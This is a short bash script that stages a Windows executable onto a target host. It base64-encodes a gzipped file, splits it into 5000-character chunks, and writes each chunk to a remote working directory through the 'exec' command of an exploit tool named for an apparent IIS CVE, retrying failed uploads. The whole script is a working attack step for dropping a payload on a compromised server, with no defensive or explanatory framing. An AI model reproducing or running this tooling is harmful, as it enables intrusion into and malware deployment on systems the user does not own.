#!/bin/bash
T="$1"; WD="$2"; W="$3"
export NEMESIIS_WORKDIR="$WD"
B64=$(base64 -w0 /tmp/svs.exe.gz)
N=$(( (${#B64} + 4999) / 5000 ))
echo "target=$T dir=$WD chunks=$N"
for i in $(seq 0 $((N-1))); do
  CH=${B64:$((i*5000)):5000}
  ok=0
  for try in 1 2 3 4 5 6; do
    if timeout 120 python3 NemesIIS-CVE-2026-142748.py exec --target "$T" --timeout 40 --winsxs "$W" \
       --cmd "echo $CH > $WD\\c$i.txt" >/tmp/up.out 2>&1; then ok=1; break; fi
    sleep 8
  done
  echo "chunk $i/$((N-1)) ok=$ok"
  [ $ok -eq 1 ] || { echo "FAILED at $i"; exit 1; }
  sleep 2
done
echo ALL_DONE
